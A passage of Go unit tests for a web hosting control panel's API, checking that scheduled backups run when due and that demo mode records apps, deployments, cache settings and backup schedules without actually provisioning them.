		`{"website_id":"web_1","frequency":"weekly","retention":5,"next_run":"`+past+`"}`)
	if code != 201 {
		t.Fatalf("create due schedule via alias: %d %v", code, out)
	}
	dueID := v6ID(t, out)
	if ran := a.runDueBackupSchedules(context.Background()); ran != 1 {
		t.Fatalf("runDueBackupSchedules ran %d, want 1", ran)
	}
	due, _ := a.store.Resource("backup_schedules", dueID)
	if fieldStr(*due, "last_run") == "" {
		t.Fatal("due schedule last_run not set")
	}
	if ran := a.runDueBackupSchedules(context.Background()); ran != 0 {
		t.Fatalf("second due run = %d, want 0 (next_run advanced)", ran)
	}
}

func TestV6DemoModeRecordsOnly(t *testing.T) {
	dir := t.TempDir()
	t.Setenv("LIRA_SECRET_KEY", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=")
	t.Setenv("LIRAPANEL_STATE", filepath.Join(dir, "state.json"))
	a := &app{store: seedStore(), sessions: newSessionStore(),
		log: slog.New(slog.NewTextHandler(io.Discard, nil))} // prov nil = demo
	mux := http.NewServeMux()
	mux.HandleFunc("POST /api/v1/auth/login", a.handleLogin)
	a.registerV6Routes(mux, a.requireAuth, a.requireRole(RoleSuperAdmin, RoleReseller))
	h := a.middleware(mux)
	admin := login(t, h, "admin@lirapanel.local")

	code, out := do(t, h, "POST", "/api/v1/apps", admin,
		`{"name":"Demo App","domain":"demo-app.example.com","runtime":"node","port":3400,"start_preset":"node-server","env":{"K":"v"}}`)
	if code != 201 || v6Fields(t, out)["status"] != "demo" ||
		!strings.Contains(v6Fields(t, out)["provisioning"].(string), "skipped (demo mode)") {
		t.Fatalf("demo app create: %d %v", code, out)
	}
	appID := v6ID(t, out)
	if code, _ := do(t, h, "POST", "/api/v1/apps/"+appID+"/restart", admin, `{}`); code != 503 {
		t.Fatalf("demo restart: got %d want 503", code)
	}
	code, out = do(t, h, "POST", "/api/v1/deployments", admin,
		`{"app_id":"`+appID+`","repo_url":"https://github.com/owner/repo.git"}`)
	if code != 201 || v6Fields(t, out)["status"] != "skipped" {
		t.Fatalf("demo deployment: %d %v", code, out)
	}
	code, out = do(t, h, "PUT", "/api/v1/websites/web_1/cache", admin, `{"redis_object_cache":true}`)
	if code != 200 {
		t.Fatalf("demo cache put: %d %v", code, out)
	}
	notes, _ := json.Marshal(out["notes"])
	mustContain(t, string(notes), "Demo mode", "demo cache note")
	code, out = do(t, h, "POST", "/api/v1/backups/schedules", admin,
		`{"website_id":"web_1","frequency":"daily","retention":3}`)
	if code != 201 {
		t.Fatalf("demo schedule create: %d %v", code, out)
	}
	if code, _ := do(t, h, "POST", "/api/v1/backups/schedules/"+v6ID(t, out)+"/run", admin, `{}`); code != 503 {
		t.Fatalf("demo schedule run: got %d want 503", code)
	}
	code, out = do(t, h, "GET", "/api/v1/cache/status", admin, "")
	if code != 200 || v6Data(t, out)["provisioning"] != false {
		t.Fatalf("demo cache status: %d %v", code, out)
	}
}
